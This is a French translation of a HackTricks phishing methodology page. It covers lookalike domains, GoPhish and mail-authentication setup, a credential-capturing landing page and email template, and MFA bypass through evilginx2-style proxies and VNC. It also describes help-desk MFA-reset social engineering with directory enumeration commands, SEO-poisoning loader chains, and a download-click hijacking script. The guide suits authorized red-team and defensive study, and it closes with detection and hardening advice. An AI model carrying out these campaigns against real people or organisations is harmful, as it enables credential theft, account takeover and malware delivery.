# <span class="translation-source-anchor" id="phishing-methodology"></span>Méthodologie de l’hameçonnage

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="methodology"></span>Méthodologie

1. Reconnaissance de la victime
   1. Sélectionnez le **domaine de la victime**.
   2. Effectuez une reconnaissance Web de base en **recherchant les portails de connexion** utilisés par la victime, puis **décidez** lequel vous allez **usurper**.
   3. Utilisez des techniques d’**OSINT** pour **trouver des adresses e-mail**.
2. Préparez l’environnement
   1. **Achetez le domaine** que vous allez utiliser pour l’évaluation d’hameçonnage
   2. **Configurez les enregistrements associés au service de messagerie** (SPF, DMARC, DKIM, rDNS)
   3. Configurez le VPS avec **gophish**
3. Préparez la campagne
   1. Préparez le **modèle d’e-mail**
   2. Préparez la **page Web** destinée à voler les identifiants
4. Lancez la campagne!

## <span class="translation-source-anchor" id="generate-similar-domain-names-or-buy-a-trusted-domain"></span>Générez des noms de domaine similaires ou achetez un domaine de confiance

### <span class="translation-source-anchor" id="domain-name-variation-techniques"></span>Techniques de variation des noms de domaine

- **Mot-clé** : le nom de domaine **contient** un **mot-clé** important du domaine d’origine (par ex., zelster.com-management.com).<sup>[[1]](#references)</sup>
- **Sous-domaine avec trait d’union** : remplacez le **point par un trait d’union** dans un sous-domaine (par ex., www-zelster.com).
- **Nouvelle extension de domaine** : même domaine avec une **nouvelle extension** (par ex., zelster.org)
- **Homoglyphe** : **remplace** une lettre du nom de domaine par des **lettres qui lui ressemblent** (par ex., zelfser.com).


{{#ref}}
homograph-attacks.md
{{#endref}}
- **Transposition :** **intervertit deux lettres** dans le nom de domaine (par ex., zelsetr.com).
- **Singularisation/pluralisation** : ajoute ou supprime un « s » à la fin du nom de domaine (par ex., zeltsers.com).
- **Omission** : **supprime une** des lettres du nom de domaine (par ex., zelser.com).
- **Répétition :** **répète une** des lettres du nom de domaine (par ex., zeltsser.com).
- **Remplacement** : Comme l’homoglyphe, mais moins discret. Il remplace l’une des lettres du nom de domaine, éventuellement par une lettre proche de la lettre d’origine sur le clavier (par ex. : zektser.com).
- **Ajout d’un sous-domaine** : Insérer un **point** dans le nom de domaine (par ex. : ze.lster.com).
- **Insertion** : **Insérer une lettre** dans le nom de domaine (par ex. : zerltser.com).
- **Point manquant** : Ajouter le TLD au nom de domaine (par ex. : zelstercom.com).

**Outils automatiques**

- [**dnstwist**](https://github.com/elceef/dnstwist)
- [**urlcrazy**](https://github.com/urbanadventurer/urlcrazy)

**Sites web**

- [https://dnstwist.it/](https://dnstwist.it)
- [https://dnstwister.report/](https://dnstwister.report)
- [https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/](https://www.internetmarketingninjas.com/tools/free-tools/domain-typo-generator/)

### <span class="translation-source-anchor" id="bitflipping"></span>Inversion de bits

Il est **possible que certains bits stockés ou en cours de communication soient automatiquement inversés** en raison de divers facteurs, comme les éruptions solaires, les rayons cosmiques ou des erreurs matérielles.

Lorsque ce concept est **appliqué aux requêtes DNS**, il est possible que le **nom de domaine reçu par le serveur DNS** ne soit pas celui demandé à l’origine.

Par exemple, la modification d’un seul bit dans le domaine « windows.com » peut le transformer en « windnws.com ».

Les attaquants peuvent **tirer parti de cette situation en enregistrant plusieurs domaines résultant de l’inversion de bits** qui ressemblent au domaine de la victime. Leur objectif est de rediriger les utilisateurs légitimes vers leur propre infrastructure.

Pour plus d’informations, consultez [https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/](https://www.bleepingcomputer.com/news/security/hijacking-traffic-to-microsoft-s-windowscom-with-bitflipping/).<sup>[[10]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="buy-a-trusted-domain"></span>Acheter un domaine fiable

Vous pouvez rechercher [https://www.expireddomains.net/](https://www.expireddomains.net) un domaine expiré que vous pourriez utiliser.\
Pour vous assurer que le domaine expiré que vous allez acheter **bénéficie déjà d’un bon référencement naturel (SEO)** , vous pouvez vérifier dans quelles catégories il figure sur :

- [http://www.fortiguard.com/webfilter](http://www.fortiguard.com/webfilter)
- [https://urlfiltering.paloaltonetworks.com/query/](https://urlfiltering.paloaltonetworks.com/query/)

## <span class="translation-source-anchor" id="discovering-emails"></span>Découvrir des adresses e-mail

- [https://github.com/laramies/theHarvester](https://github.com/laramies/theHarvester) (100 % gratuit)
- [https://phonebook.cz/](https://phonebook.cz) (100 % gratuit)
- [https://maildb.io/](https://maildb.io)
- [https://hunter.io/](https://hunter.io)
- [https://anymailfinder.com/](https://anymailfinder.com)

Pour **découvrir d’autres** adresses e-mail valides ou **vérifier celles** que vous avez déjà trouvées, vous pouvez vérifier s’il est possible de les deviner par force brute sur les serveurs SMTP de la victime. [Découvrez ici comment vérifier ou trouver des adresses e-mail](../../network-services-pentesting/pentesting-smtp/index.html#username-bruteforce-enumeration).\
De plus, n’oubliez pas que si les utilisateurs utilisent **un portail web pour accéder à leurs e-mails**, vous pouvez vérifier s’il est vulnérable à la **recherche de noms d’utilisateur par force brute** et exploiter la vulnérabilité, le cas échéant.

## <span class="translation-source-anchor" id="configuring-gophish"></span>Configuration de GoPhish

### Installation

Vous pouvez le télécharger depuis [https://github.com/gophish/gophish/releases/tag/v0.11.0](https://github.com/gophish/gophish/releases/tag/v0.11.0)

Téléchargez-le et décompressez-le dans `/opt/gophish`, puis exécutez `/opt/gophish/gophish`\
Un mot de passe pour l’utilisateur admin sur le port 3333 sera affiché dans la sortie. Accédez donc à ce port et utilisez ces identifiants pour modifier le mot de passe admin. Vous devrez peut-être rediriger ce port vers votre machine locale :

```bash
ssh -L 3333:127.0.0.1:3333 <user>@<ip>
```

### Configuration

**Configuration du certificat TLS**

Avant cette étape, vous devriez **déjà avoir acheté le nom de domaine** que vous allez utiliser, et celui-ci doit **pointer** vers l’**adresse IP du VPS** sur lequel vous configurez **gophish**.

```bash
DOMAIN="<domain>"
wget https://dl.eff.org/certbot-auto
chmod +x certbot-auto
sudo apt install snapd
sudo snap install core
sudo snap refresh core
sudo apt-get remove certbot
sudo snap install --classic certbot
sudo ln -s /snap/bin/certbot /usr/bin/certbot
certbot certonly --standalone -d "$DOMAIN"
mkdir /opt/gophish/ssl_keys
cp "/etc/letsencrypt/live/$DOMAIN/privkey.pem" /opt/gophish/ssl_keys/key.pem
cp "/etc/letsencrypt/live/$DOMAIN/fullchain.pem" /opt/gophish/ssl_keys/key.crt​
```

**Configuration de la messagerie**

Commencez l’installation : `apt-get install postfix`

Ajoutez ensuite le domaine aux fichiers suivants :

- `/etc/postfix/virtual_domains`
- `/etc/postfix/transport`
- `/etc/postfix/virtual_regexp`

Modifiez également ces variables dans `/etc/postfix/main.cf` :

`myhostname = <domain>`\
`mydestination = $myhostname, <domain>, localhost.com, localhost`

Enfin, modifiez les fichiers **`/etc/hostname`** et **`/etc/mailname`** pour y indiquer votre nom de domaine, puis **redémarrez votre VPS.**

Créez maintenant un **enregistrement DNS A** de `mail.<domain>` pointant vers l’**adresse IP** du VPS, ainsi qu’un **enregistrement DNS MX** pointant vers `mail.<domain>`

Testons maintenant l’envoi d’un e-mail :

```bash
apt install mailutils
echo "This is the body of the email" | mail -s "This is the subject line" test@email.com
```

**Configuration de Gophish**

Arrêtez l’exécution de Gophish et configurons-le.\
Modifiez `/opt/gophish/config.json` comme suit (notez l’utilisation de https) :

```bash
{
        "admin_server": {
                "listen_url": "127.0.0.1:3333",
                "use_tls": true,
                "cert_path": "gophish_admin.crt",
                "key_path": "gophish_admin.key"
        },
        "phish_server": {
                "listen_url": "0.0.0.0:443",
                "use_tls": true,
                "cert_path": "/opt/gophish/ssl_keys/key.crt",
                "key_path": "/opt/gophish/ssl_keys/key.pem"
        },
        "db_name": "sqlite3",
        "db_path": "gophish.db",
        "migrations_prefix": "db/db_",
        "contact_address": "",
        "logging": {
                "filename": "",
                "level": ""
        }
}
```

**Configurer le service Gophish**

Pour créer le service Gophish afin qu’il puisse démarrer automatiquement et être géré comme un service, vous pouvez créer le fichier `/etc/init.d/gophish` avec le contenu suivant :

```bash
#!/bin/bash
# /etc/init.d/gophish
# initialization file for stop/start of gophish application server
#
# chkconfig: - 64 36
# description: stops/starts gophish application server
# processname:gophish
# config:/opt/gophish/config.json
# From https://github.com/gophish/gophish/issues/586

# define script variables

processName=Gophish
process=gophish
appDirectory=/opt/gophish
logfile=/var/log/gophish/gophish.log
errfile=/var/log/gophish/gophish.error

start() {
    echo 'Starting '${processName}'...'
    cd ${appDirectory}
    nohup ./$process >>$logfile 2>>$errfile &
    sleep 1
}

stop() {
    echo 'Stopping '${processName}'...'
    pid=$(/bin/pidof ${process})
    kill ${pid}
    sleep 1
}

status() {
    pid=$(/bin/pidof ${process})
    if [["$pid" != ""| "$pid" != "" ]]; then
        echo ${processName}' is running...'
    else
        echo ${processName}' is not running...'
    fi
}

case $1 in
    start|stop|status) "$1" ;;
esac
```

Terminez la configuration du service et vérifiez son fonctionnement en exécutant :

```bash
mkdir /var/log/gophish
chmod +x /etc/init.d/gophish
update-rc.d gophish defaults
#Check the service
service gophish start
service gophish status
ss -l | grep "3333\|443"
service gophish stop
```

## <span class="translation-source-anchor" id="configuring-mail-server-and-domain"></span>Configuration du serveur de messagerie et du domaine

### <span class="translation-source-anchor" id="wait--be-legit"></span>Patientez et restez légitime

Plus un domaine est ancien, moins il risque d’être détecté comme spam. Vous devriez donc attendre le plus longtemps possible (au moins une semaine) avant l’évaluation de phishing. De plus, si vous ajoutez une page sur un secteur ayant une bonne réputation, la réputation obtenue sera meilleure.

Notez que même si vous devez attendre une semaine, vous pouvez terminer toute la configuration dès maintenant.

### <span class="translation-source-anchor" id="configure-reverse-dns-rdns-record"></span>Configurer l’enregistrement DNS inversé (rDNS)

Configurez un enregistrement rDNS (PTR) qui résout l’adresse IP du VPS en nom de domaine.

### <span class="translation-source-anchor" id="sender-policy-framework-spf-record"></span>Enregistrement SPF (Sender Policy Framework)

Vous devez **configurer un enregistrement SPF pour le nouveau domaine**. Si vous ne savez pas ce qu'est un enregistrement SPF, [**lisez cette page**](../../network-services-pentesting/pentesting-smtp/index.html#spf).

Vous pouvez utiliser [https://www.spfwizard.net/](https://www.spfwizard.net) pour générer votre stratégie SPF (utilisez l'adresse IP du serveur VPS).

![Formulaire de l'assistant SPF pour générer un enregistrement SPF pour un domaine d'hameçonnage](<../../images/image (1037).png>)

Voici le contenu à définir dans un enregistrement TXT du domaine :

```bash
v=spf1 mx a ip4:ip.ip.ip.ip ?all
```

### <span class="translation-source-anchor" id="domain-based-message-authentication-reporting--conformance-dmarc-record"></span>Enregistrement DMARC (Domain-based Message Authentication, Reporting & Conformance)

Vous devez **configurer un enregistrement DMARC pour le nouveau domaine**. Si vous ne savez pas ce qu'est un enregistrement DMARC, [**lisez cette page**](../../network-services-pentesting/pentesting-smtp/index.html#dmarc).

Vous devez créer un nouvel enregistrement DNS TXT pointant vers le nom d'hôte `_dmarc.<domain>` avec le contenu suivant :

```bash
v=DMARC1; p=none
```

### <span class="translation-source-anchor" id="domainkeys-identified-mail-dkim"></span>Courrier identifié par clés de domaine (DKIM)

Vous devez **configurer DKIM pour le nouveau domaine**. Si vous ne savez pas ce qu'est un enregistrement DKIM, [**lisez cette page**](../../network-services-pentesting/pentesting-smtp/index.html#dkim).

Ce tutoriel est basé sur : [https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy](https://www.digitalocean.com/community/tutorials/how-to-install-and-configure-dkim-with-postfix-on-debian-wheezy).<sup>[[5]](#references)</sup>

> [!TIP]
> Vous devez concaténer les deux valeurs B64 générées par la clé DKIM :
>
> ```
> v=DKIM1; h=sha256; k=rsa; p=MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEA0wPibdqPtzYk81njjQCrChIcHzxOp8a1wjbsoNtka2X9QXCZs+iXkvw++QsWDtdYu3q0Ofnr0Yd/TmG/Y2bBGoEgeE+YTUG2aEgw8Xx42NLJq2D1pB2lRQPW4IxefROnXu5HfKSm7dyzML1gZ1U0pR5X4IZCH0wOPhIq326QjxJZm79E1nTh3xj" "Y9N/Dt3+fVnIbMupzXE216TdFuifKM6Tl6O/axNsbswMS1TH812euno8xRpsdXJzFlB9q3VbMkVWig4P538mHolGzudEBg563vv66U8D7uuzGYxYT4WS8NVm3QBMg0QKPWZaKp+bADLkOSB9J2nUpk4Aj9KB5swIDAQAB
> ```

### <span class="translation-source-anchor" id="test-your-email-configuration-score"></span>Tester le score de configuration de votre messagerie

Vous pouvez le faire à l'aide de [https://www.mail-tester.com/](https://www.mail-tester.com)\
. Il suffit d'accéder à la page et d'envoyer un e-mail à l'adresse qui vous est indiquée :

```bash
echo "This is the body of the email" | mail -s "This is the subject line" test-iimosa79z@srv1.mail-tester.com
```

Vous pouvez également **vérifier la configuration de votre messagerie** en envoyant un e-mail à `check-auth@verifier.port25.com` et en **lisant la réponse** (pour cela, vous devrez **ouvrir** le port **25** et consulter la réponse dans le fichier _/var/mail/root_ si vous envoyez l'e-mail en tant que root).\
Vérifiez que vous réussissez tous les tests :

```bash
==========================================================
Summary of Results
==========================================================
SPF check:          pass
DomainKeys check:   neutral
DKIM check:         pass
Sender-ID check:    pass
SpamAssassin check: ham
```

Vous pouvez également envoyer un **message à un compte Gmail que vous contrôlez**, puis vérifier les **en-têtes de l'e-mail** dans la boîte de réception Gmail. `dkim=pass` doit apparaître dans le champ d'en-tête `Authentication-Results`.

```
Authentication-Results: mx.google.com;
       spf=pass (google.com: domain of contact@example.com designates --- as permitted sender) smtp.mail=contact@example.com;
       dkim=pass header.i=@example.com;
```

### <span class="translation-source-anchor" id="removing-from-spamhouse-blacklist"></span>​Retrait de la liste noire Spamhouse

La page [www.mail-tester.com](https://www.mail-tester.com) peut vous indiquer si votre domaine est bloqué par Spamhouse. Vous pouvez demander le retrait de votre domaine/IP à l'adresse suivante : ​[https://www.spamhaus.org/lookup/](https://www.spamhaus.org/lookup/)

### <span class="translation-source-anchor" id="removing-from-microsoft-blacklist"></span>Retrait de la liste noire de Microsoft

​​Vous pouvez demander le retrait de votre domaine/IP à l'adresse [https://sender.office.com/](https://sender.office.com).

## <span class="translation-source-anchor" id="create--launch-gophish-campaign"></span>Créer et lancer une campagne GoPhish

### <span class="translation-source-anchor" id="sending-profile"></span>Profil d'envoi

- Choisissez un **nom permettant d'identifier** le profil d'expéditeur.
- Choisissez le compte à partir duquel vous allez envoyer les e-mails d'hameçonnage. Suggestions : _noreply, support, servicedesk, salesforce..._
- Vous pouvez laisser le nom d’utilisateur et le mot de passe vides, mais veillez à cocher « Ignorer les erreurs de certificat »

![Créer et lancer une campagne GoPhish - Profil d’envoi : vous pouvez laisser le nom d’utilisateur et le mot de passe vides, mais veillez à cocher « Ignorer les erreurs de certificat »](<../../images/image (253) (1) (2) (1) (1) (2) (2) (3) (3) (5) (3) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (1) (10) (15) (2).png>)

> [!TIP]
> Il est recommandé d’utiliser la fonctionnalité « **Envoyer un e-mail de test** » afin de vérifier que tout fonctionne.\
> Je recommande d’**envoyer les e-mails de test à des adresses jetables de 10 minutes** afin d’éviter d’être mis sur liste noire pendant les tests.

### <span class="translation-source-anchor" id="email-template"></span>Modèle d’e-mail

- Donnez un **nom permettant d’identifier** le modèle
- Puis rédigez un **objet** (rien d’étrange, simplement quelque chose que vous pourriez vous attendre à lire dans un e-mail ordinaire)
- Veillez à cocher « **Ajouter une image de suivi** »
- Rédigez le **modèle d’e-mail** (vous pouvez utiliser des variables, comme dans l’exemple suivant) :

```html
<html>
<head>
    <title></title>
</head>
<body>
<p class="MsoNormal"><span style="font-size:10.0pt;font-family:&quot;Verdana&quot;,sans-serif;color:black">Dear {{.FirstName}} {{.LastName}},</span></p>
<br />
Note: We require all user to login an a very suspicios page before the end of the week, thanks!<br />
<br />
Regards,</span></p>

WRITE HERE SOME SIGNATURE OF SOMEONE FROM THE COMPANY

<p>{{.Tracker}}</p>
</body>
</html>
```

Notez que **pour renforcer la crédibilité de l’e-mail**, il est recommandé d’utiliser une signature tirée d’un e-mail du client. Voici quelques suggestions :

- Envoyez un e-mail à une **adresse inexistante** et vérifiez si la réponse contient une signature.
- Recherchez des **adresses e-mail publiques** comme info@ex.com, press@ex.com ou public@ex.com, envoyez-leur un e-mail et attendez une réponse.
- Essayez de contacter une **adresse valide découverte** et attendez une réponse.

![Profil d’envoi - Modèle d’e-mail : essayez de contacter une adresse valide découverte et attendez une réponse](<../../images/image (80).png>)

> [!TIP]
> Le modèle d’e-mail permet également d’**joindre des fichiers**. Si vous souhaitez aussi voler des défis NTLM à l’aide de fichiers ou de documents spécialement conçus, [consultez cette page](../../windows-hardening/ntlm/places-to-steal-ntlm-creds.md).

### <span class="translation-source-anchor" id="landing-page"></span>Page d’atterrissage

- Saisissez un **nom**
- **Rédigez le code HTML** de la page Web. Notez que vous pouvez **importer** des pages Web.
- Cochez **Capturer les données soumises** et **Capturer les mots de passe**
- Définissez une **redirection**

![Modèle d’e-mail - Page d’atterrissage : cochez Capturer les données soumises et Capturer les mots de passe](<../../images/image (826).png>)

> [!TIP]
> En général, vous devrez modifier le code HTML de la page et effectuer quelques tests en local (par exemple, à l’aide d’un serveur Apache) **jusqu’à obtenir le résultat souhaité.** Ensuite, saisissez ce code HTML dans la zone prévue à cet effet.\
> Notez que si vous devez **utiliser des ressources statiques** pour le HTML (par exemple, des fichiers CSS et JS), vous pouvez les enregistrer dans _**/opt/gophish/static/endpoint**_ puis y accéder depuis _**/static/\<filename>**_

> [!TIP]
> Pour la redirection, vous pouvez **rediriger les utilisateurs vers la page Web principale légitime** de la victime, ou les rediriger vers _/static/migration.html_ par exemple, afficher une **roue de chargement (**[**https://loading.io/**](https://loading.io)**) pendant 5 secondes, puis indiquer que le processus a réussi**.

### <span class="translation-source-anchor" id="users--groups"></span>Utilisateurs et groupes

- Définir un nom
- **Importer les données** (notez que pour utiliser le modèle de l’exemple, vous aurez besoin du prénom, du nom et de l’adresse e-mail de chaque utilisateur)

![Page de destination - Utilisateurs et groupes : importer les données (notez que pour utiliser le modèle de l’exemple, vous aurez besoin du prénom, du nom et de l’adresse e-mail de chaque utilisateur)](<../../images/image (163).png>)

### <span class="translation-source-anchor" id="campaign"></span>Campagne

Enfin, créez une campagne en sélectionnant un nom, le modèle d’e-mail, la page de destination, l’URL, le profil d’envoi et le groupe. Notez que l’URL sera le lien envoyé aux victimes

Notez que le **profil d’envoi permet d’envoyer un e-mail de test pour voir à quoi ressemblera l’e-mail d’hameçonnage final** :

![Utilisateurs et groupes - Campagne : notez que le profil d’envoi permet d’envoyer un e-mail de test pour voir à quoi ressemblera l’e-mail d’hameçonnage final](<../../images/image (192).png>)

Une fois que tout est prêt, il suffit de lancer la campagne!

## <span class="translation-source-anchor" id="website-cloning"></span>Clonage de site Web

Si, pour une raison quelconque, vous souhaitez cloner le site Web, consultez la page suivante :


{{#ref}}
clone-a-website.md
{{#endref}}

## <span class="translation-source-anchor" id="c2-gated-certificate-repair-lure-on-a-compromised-site"></span>Leurre de réparation de certificat contrôlé par C2 sur un site compromis

Du JavaScript injecté sur un site légitime peut réserver un leurre de point d’eau aux visiteurs sous Windows et à l’hôte visé, puis interroger un point de terminaison de l’opérateur avant de remplacer la page. Dans un flux observé, `GET /image-check?t=<datetime>` permettait au serveur de sélectionner les visiteurs selon leur adresse IP et leur géolocalisation : **une réponse HTTP 200 conservait la page réelle**, tandis qu’une absence de réponse entraînait son remplacement par un faux avertissement Chrome de certificat, localisé. Il s’agit d’un remplacement de page côté client, et non d’une erreur TLS du navigateur ; la branche sans réponse du C2 constitue le leurre : un échec de la vérification ne laisse donc pas la page intacte.<sup>[[16]](#references)</sup>

Le bouton **Installer le certificat** de l’avertissement envoyait `POST /report-url` avec un corps JSON contenant `window.location.href` et lançait le téléchargement d’un fichier MSI. L’installateur nécessitait toujours que l’utilisateur l’exécute. Après son exécution, la porte dérobée envoyait `/register-ip` ; le serveur pouvait alors renvoyer la réponse correspondant à la page normale lors de visites ultérieures de cet hôte. Les trois requêtes permettent de distinguer la sélection des visiteurs, un clic et l’exécution ; un téléchargement à lui seul ne prouve pas que l’installateur a été exécuté.<sup>[[16]](#references)</sup>

## <span class="translation-source-anchor" id="backdoored-documents--files"></span>Documents et fichiers compromis

Dans certaines évaluations d’hameçonnage (principalement pour les équipes Red Team), vous voudrez également **envoyer des fichiers contenant une sorte de porte dérobée** (peut-être un C2, ou simplement quelque chose qui déclenchera une authentification).\
Consultez la page suivante pour quelques exemples :


{{#ref}}
phishing-documents.md
{{#endref}}

## <span class="translation-source-anchor" id="phishing-mfa"></span>Hameçonnage MFA

### <span class="translation-source-anchor" id="via-proxy-mitm"></span>Via un proxy MitM

L’attaque précédente est assez ingénieuse, car vous falsifiez un véritable site Web et récupérez les informations saisies par l’utilisateur. Malheureusement, si l’utilisateur n’a pas saisi le bon mot de passe ou si l’application que vous avez falsifiée est configurée avec une authentification à deux facteurs, **ces informations ne vous permettront pas d’usurper l’identité de l’utilisateur piégé**.

C’est là que des outils comme [**evilginx2**](https://github.com/kgretzky/evilginx2), [**CredSniper**](https://github.com/ustayready/CredSniper) et [**muraena**](https://github.com/muraenateam/muraena) sont utiles. Cet outil vous permet de générer une attaque de type MitM. En gros, les attaques fonctionnent de la manière suivante :

1. Vous **usurpez le formulaire de connexion** de la véritable page Web.
2. L’utilisateur **envoie** ses **identifiants** à votre fausse page, et l’outil les transmet à la véritable page Web, **en vérifiant si les identifiants fonctionnent**.
3. Si le compte est configuré avec l’**authentification à deux facteurs**, la page MitM la demande et, une fois que l’**utilisateur la saisit** , l’outil la transmet à la véritable page Web.
4. Une fois l’utilisateur authentifié, vous (en tant qu’attaquant) aurez **capturé les identifiants, le code d’authentification à deux facteurs, le cookie et toutes les informations** de chacune des interactions réalisées pendant que l’outil effectue une attaque MitM.

### Via VNC

Et si, au lieu de **rediriger la victime vers une page malveillante** ressemblant à l’originale, vous l’envoyiez vers une **session VNC avec un navigateur connecté au véritable site web** ? Vous pourrez voir ce qu’elle fait, voler son mot de passe, le MFA utilisé, ses cookies…\
Vous pouvez le faire avec [**EvilnVNC**](https://github.com/JoelGMSec/EvilnoVNC).<sup>[[3]](#references)[[4]](#references)</sup>

## <span class="translation-source-anchor" id="detecting-the-detection"></span>Détecter la détection

Évidemment, l’un des meilleurs moyens de savoir si vous avez été démasqué consiste à **rechercher votre domaine dans les listes noires**. S’il y figure, cela signifie que votre domaine a été détecté comme suspect.\
Un moyen simple de vérifier si votre domaine figure sur une liste noire consiste à utiliser [https://malwareworld.com/](https://malwareworld.com)

Cependant, il existe d’autres moyens de savoir si la victime **recherche activement dans la nature des activités d’hameçonnage suspectes** , comme expliqué dans :


{{#ref}}
detecting-phising.md
{{#endref}}

Vous pouvez **acheter un domaine dont le nom est très similaire** à celui de la victime **et/ou générer un certificat** pour un **sous-domaine** d’un domaine que vous contrôlez, **contenant** le **mot-clé** du domaine de la victime. Si la **victime** établit une quelconque **interaction DNS ou HTTP** avec ceux-ci, vous saurez qu’elle **recherche activement** des domaines suspects et que vous devrez être très discret.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="evaluate-the-phishing"></span>Évaluer l’hameçonnage

Utilisez [**Phishious** ](https://github.com/Rices/Phishious)pour évaluer si votre e-mail va finir dans le dossier des courriers indésirables, être bloqué ou aboutir.

## <span class="translation-source-anchor" id="high-touch-identity-compromise-help-desk-mfa-reset"></span>Compromission d’identité à haut niveau de contact (réinitialisation du MFA par le service d’assistance)

Les groupes d’intrusion modernes délaissent de plus en plus les leurres par e-mail et **ciblent directement les processus du service d’assistance et de récupération d’identité** pour contourner le MFA.  L’attaque repose entièrement sur l’exploitation des outils légitimes : une fois que l’opérateur a obtenu des identifiants valides, il se déplace latéralement à l’aide des outils d’administration intégrés — aucun logiciel malveillant n’est nécessaire.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="attack-flow"></span>Déroulement de l’attaque
1. Reconnaissance de la victime 
   * Collecter des informations personnelles et professionnelles sur LinkedIn, dans des fuites de données, sur GitHub public, etc.  
   * Repérer les identités à forte valeur (cadres dirigeants, informatique, finances) et déterminer la **procédure exacte du service d’assistance** pour réinitialiser les mots de passe et le MFA.
2. Ingénierie sociale en temps réel  
   * Appeler le service d’assistance ou le contacter sur Teams ou par chat en se faisant passer pour la cible (souvent avec un **numéro d’appelant usurpé** ou une **voix clonée**).  
   * Fournir les données personnelles précédemment recueillies pour réussir la vérification fondée sur des connaissances.  
   * Convaincre l’agent de **réinitialiser le secret MFA** ou d’effectuer un **échange de carte SIM** sur un numéro de mobile enregistré.
3. Actions immédiates après l’accès (≤60 min dans les cas réels)  
   * Établir un point d’ancrage via n’importe quel portail SSO web.  
   * Énumérer AD / AzureAD à l’aide des outils intégrés (sans déposer de fichiers binaires) :
     ```powershell
     # list directory groups & privileged roles
     Get-ADGroup -Filter * -Properties Members | ?{$_.Members -match $env:USERNAME}

     # AzureAD / Graph – list directory roles
     Get-MgDirectoryRole | ft DisplayName,Id

     # Enumerate devices the account can login to
     Get-MgUserRegisteredDevice -UserId <user@corp.local>
     ```
   * Mouvement latéral avec **WMI**, **PsExec** ou des agents **RMM** légitimes déjà autorisés dans l’environnement.

### <span class="translation-source-anchor" id="detection--mitigation"></span>Détection et atténuation
* Traitez la récupération d’identité par le service d’assistance comme une **opération privilégiée** : exigez une authentification renforcée et l’approbation d’un responsable.
* Déployez des règles **ITDR (détection et réponse aux menaces sur les identités)** / **UEBA** qui déclenchent une alerte en cas de :  
  * Changement de méthode MFA suivi d’une authentification depuis un nouvel appareil ou une nouvelle zone géographique.  
  * Élévation immédiate des privilèges du même principal (utilisateur → administrateur).  
* Enregistrez les appels au service d’assistance et imposez un **rappel à un numéro déjà enregistré** avant toute réinitialisation.
* Mettez en œuvre l’accès **juste-à-temps (JIT) / privilégié** afin que les comptes nouvellement réinitialisés n’héritent **pas** automatiquement de jetons à privilèges élevés.

---

## <span class="translation-source-anchor" id="at-scale-deception--seo-poisoning--clickfix-campaigns"></span>Tromperie à grande échelle – empoisonnement SEO et campagnes « ClickFix »
Les groupes cybercriminels généralistes compensent le coût des opérations ciblées par des attaques de masse qui font des **moteurs de recherche et des réseaux publicitaires leurs canaux de diffusion**.<sup>[[6]](#references)</sup>

1. L’**empoisonnement SEO / la publicité malveillante** propulse un faux résultat, tel que `chromium-update[.]site`, en tête des annonces des moteurs de recherche.
2. La victime télécharge un petit **chargeur de première étape** (souvent au format JS/HTA/ISO). Exemples observés par Unit 42 :
   * `RedLine stealer`
   * `Lumma stealer`
   * `Lampion Trojan`
3. Le chargeur exfiltre les cookies du navigateur et les bases de données d’identifiants, puis récupère un **chargeur furtif** qui décide – *en temps réel* – de déployer :
   * Un RAT (par ex. AsyncRAT, RustDesk)
   * Un rançongiciel / un effaceur de données
   * Un composant de persistance (clé Run du registre et tâche planifiée)

### <span class="translation-source-anchor" id="hardening-tips"></span>Conseils de renforcement de la sécurité
* Bloquez les domaines récemment enregistrés et appliquez le **filtrage DNS / URL avancé** aux *annonces des moteurs de recherche* , ainsi qu’aux e-mails.
* Limitez l’installation de logiciels aux packages MSI signés ou provenant du Store ; interdisez l’exécution de `HTA`, `ISO` et `VBS` par stratégie.
* Surveillez les processus enfants des navigateurs qui lancent des programmes d’installation :
  ```yaml
  - parent_image: /Program Files/Google/Chrome/*
    and child_image: *\\*.exe
  ```
* Recherchez les LOLBins fréquemment détournés par les chargeurs de première étape (par ex. `regsvr32`, `curl`, `mshta`).

### <span class="translation-source-anchor" id="download-button-click-hijacking-with-tds-handoff"></span>Détournement du clic sur le bouton de téléchargement avec redirection via un TDS
Certains faux portails logiciels conservent l’attribut `href` visible du téléchargement, qui pointe vers la **véritable** URL GitHub/de la version publiée, mais détournent la **première** interaction de l’utilisateur en JavaScript et redirigent la victime vers une chaîne de **système de distribution du trafic (TDS)** à la place.<sup>[[9]](#references)</sup>

```javascript
const cachedOpen = window.open;
document.addEventListener(isChromeDesktop() ? "mousedown" : "click", (e) => {
  if (!isEligibleClick(e.target)) return;
  cachedOpen(generateRuntimeURL({referrer: location.href, userDestination: extractClickedLink(e.target)}));
  e.stopImmediatePropagation();
  e.preventDefault();
}, true);
```

Caractéristiques clés :
- Le hook s’exécute généralement pendant la **phase de capture** (`true`) sur `document`, et se déclenche donc avant les gestionnaires du site.
- Chrome utilise souvent `mousedown` au lieu de `click` pour maintenir la redirection liée à un **geste utilisateur** valide et mieux contourner le blocage des fenêtres pop-up.
- Certaines variantes ouvrent à l’avance `about:blank` ou simulent des clics `<a target="_blank">` et n’attribuent l’URL TDS que plus tard.
- Les limites côté navigateur sont souvent stockées dans `localStorage` ; le **premier clic** peut donc mener au logiciel malveillant, tandis que les actualisations ou nouvelles tentatives retombent sur le lien visible, d’apparence inoffensive.
- Le TDS peut appliquer des critères selon le référent, le domaine d’entrée, la zone géographique, l’empreinte du navigateur/de l’appareil, les contrôles VPN/centre de données, le contexte du clic et des compteurs par session, ce qui rend les relectures par les analystes non déterministes.

Pistes pour les défenseurs :
- Comparez le **href** `href` à la cible de navigation **réelle** générée au moment du clic.
- Recherchez les gestionnaires `document.addEventListener(..., true)` qui appellent à la fois `preventDefault()` et `stopImmediatePropagation()` autour de `window.open`, de `about:blank` ou de clics simulés sur des ancres.
- Considérez les groupes de domaines de téléchargement de logiciels récemment enregistrés qui chargent tous la même étape CloudFront/JS comme un indicateur fort d’un schéma d’empoisonnement SEO/TDS.

